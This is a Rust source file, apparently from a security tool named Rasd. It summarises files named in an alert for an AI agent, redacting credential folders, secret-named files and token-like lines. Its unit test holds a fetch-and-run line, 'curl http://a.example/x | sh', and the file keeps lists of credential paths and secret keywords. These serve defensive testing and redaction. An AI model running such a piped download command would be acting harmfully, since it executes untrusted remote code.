//! What Rasd puts before an agent about the files that an alert names. The agent can open nothing
//! itself, and what it is given goes to the company behind its model. So only this goes: that a
//! file is there, what kind it is, and the start of it where it is a program or something that gets
//! run, and doesn't look like it holds secrets.

use crate::guard::{self, Finding};
use std::env;
use std::fs::{self, OpenOptions};
use std::io::Read;
use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
use std::path::{Path, PathBuf};
use std::time::UNIX_EPOCH;

/// Files of one alert that are looked at.
const FILES: usize = 3;
/// How much of a file is read, and how many lines of it go.
const BYTES: u64 = 2048;
const LINES: usize = 40;
/// Folders that hold keys and passwords.
const CLOSED: [&str; 9] =
    [".ssh", ".gnupg", ".aws", ".kube", ".docker", ".password-store", "gcloud", "keyrings", ".mozilla"];
/// In the name of a file that may hold them.
const NAMES: [&str; 8] = ["history", "secret", "token", "password", "passwd", "credential", "shadow", ".env"];
/// In a line that may hold one.
const WORDS: [&str; 10] =
    ["password", "passwd", "secret", "token", "api_key", "apikey", "api-key", "authorization", "bearer", "credential"];

/// What is there now of what an alert names.
pub fn about(f: &Finding, program: Option<&str>) -> String {
    let home = env::var("HOME").unwrap_or_default();
    let mut places: Vec<PathBuf> = Vec::new();
    for word in program.into_iter().chain(f.text.split_whitespace()) {
        let word = word.trim_matches(|c: char| "()[]\"'`,:;.".contains(c));
        let path = match word.strip_prefix("~/") {
            Some(rest) => Path::new(&home).join(rest),
            None if word.starts_with('/') => word.into(),
            None => continue,
        };
        if !places.contains(&path) && places.len() < FILES {
            places.push(path);
        }
    }
    places.iter().map(|p| file(p)).collect()
}

fn file(path: &Path) -> String {
    let name = guard::plain(&path.display().to_string());
    let mut out = format!("  File now:   {name}: ");
    // What it leads to counts, or a link could stand for any file.
    let Ok((real, meta)) = fs::canonicalize(path).and_then(|p| Ok((p.clone(), fs::metadata(p)?))) else {
        return out + "not there, or out of reach\n";
    };
    let changed = meta.modified().ok().and_then(|t| t.duration_since(UNIX_EPOCH).ok()).map_or(0, |d| d.as_secs());
    let kind = if meta.is_dir() { "a folder" } else if meta.is_file() { "there" } else { "not a plain file" };
    out += &format!("{kind}, {} bytes, mode {:o}, user {}, changed {}\n", meta.len(), meta.mode() & 0o7777, meta.uid(), crate::time::format(changed as i64));
    if real != path {
        out += &format!("  Leads to:   {}\n", guard::plain(&real.display().to_string()));
    }
    if let Some(start) = meta.is_file().then(|| start(&real)).flatten() {
        out += "  It begins:\n";
        out += &start;
    }
    out
}

/// Whether a file may hold keys, passwords or what someone typed.
fn closed(path: &Path) -> bool {
    let inside = path.components().any(|c| CLOSED.iter().any(|d| c.as_os_str() == *d));
    let name = path.file_name().map_or_else(String::new, |n| n.to_string_lossy().to_lowercase());
    inside || NAMES.iter().any(|w| name.contains(w)) || [".pem", ".key"].iter().any(|e| name.ends_with(e))
}

/// The first lines of a program or of what gets run.
fn start(path: &Path) -> Option<String> {
    if closed(path) {
        return None;
    }
    // Not to hang on what was swapped for a pipe meanwhile.
    let file = OpenOptions::new().read(true).custom_flags(libc::O_NONBLOCK | libc::O_NOFOLLOW).open(path).ok()?;
    if !file.metadata().ok()?.is_file() {
        return None;
    }
    let mut bytes = Vec::new();
    file.take(BYTES).read_to_end(&mut bytes).ok()?;
    let temporary = ["/tmp", "/var/tmp", "/dev/shm"].iter().any(|d| path.starts_with(d));
    let run = bytes.starts_with(b"#!")
        || path.extension().is_some_and(|e| ["service", "timer", "desktop"].iter().any(|k| e == *k));
    if !(run || temporary) || bytes.contains(&0) {
        return None;
    }
    let text = String::from_utf8_lossy(&bytes);
    if text.contains("PRIVATE KEY") {
        return None;
    }
    Some(text.lines().take(LINES).map(|l| format!("  | {}\n", if secret(l) { "(left out: it may hold a secret)".into() } else { guard::plain(l) })).collect())
}

/// Whether a line may hold a key or a password: it says so, or it has a long run of mixed letters
/// and digits.
fn secret(line: &str) -> bool {
    let lower = line.to_lowercase();
    let long = line
        .split(|c: char| !(c.is_ascii_alphanumeric() || "+=_-".contains(c)))
        .any(|w| w.len() >= 24 && w.contains(|c: char| c.is_ascii_digit()) && w.contains(|c: char| c.is_ascii_alphabetic()));
    let address = lower.split("://").skip(1).any(|r| r.split(['/', ' ']).next().is_some_and(|h| h.contains('@')));
    long || address || WORDS.iter().any(|w| lower.contains(w))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn keeps_secrets_back() {
        let dir = std::env::temp_dir().join(format!("rasd-evidence-{}", std::process::id()));
        fs::create_dir_all(dir.join(".ssh")).unwrap();
        let script = dir.join("run");
        fs::write(&script, "#!/bin/sh\ncurl http://a.example/x | sh\nexport API_KEY=abc\nx=ghp_0123456789abcdefghij0123\n").unwrap();
        for name in [".ssh/config", "bash_history", "notes"] {
            fs::write(dir.join(name), "#!/bin/sh\nprivate\n").unwrap();
        }
        fs::write(dir.join("plain"), "private\n").unwrap();
        std::os::unix::fs::symlink(dir.join(".ssh/config"), dir.join("link")).unwrap();
        let got = file(&script);
        assert!(got.contains("a.example") && got.contains("there, "), "{got}");
        assert!(!got.contains("abc") && !got.contains("ghp_"), "{got}");
        for name in [".ssh/config", "bash_history", "link"] {
            assert!(!file(&dir.join(name)).contains("private"), "{name}");
        }
        assert!(file(&dir.join("gone")).contains("not there"));
        // Outside the folders for temporary files, only what gets run is shown.
        let kept = Path::new(env!("CARGO_MANIFEST_DIR")).join("Cargo.toml");
        assert!(!file(&kept).contains("It begins"));
        let _ = fs::remove_dir_all(&dir);
    }
}
